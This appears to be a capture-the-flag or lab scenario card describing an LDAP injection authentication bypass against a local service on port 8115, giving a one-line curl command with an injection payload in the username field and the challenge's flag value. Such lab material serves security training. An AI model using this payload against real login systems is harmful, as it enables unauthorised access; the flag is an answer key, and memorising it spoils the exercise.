# Scenario 115 — LDAP injection bypassing authentication

**Port:** 8115 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** LDAPI

`curl -d 'u=admin)(uid=*&p=*' http://localhost:8115/login`.

## Flag
`FLAG{5bc3c7788dc45ac365e5c1218cbef845}`
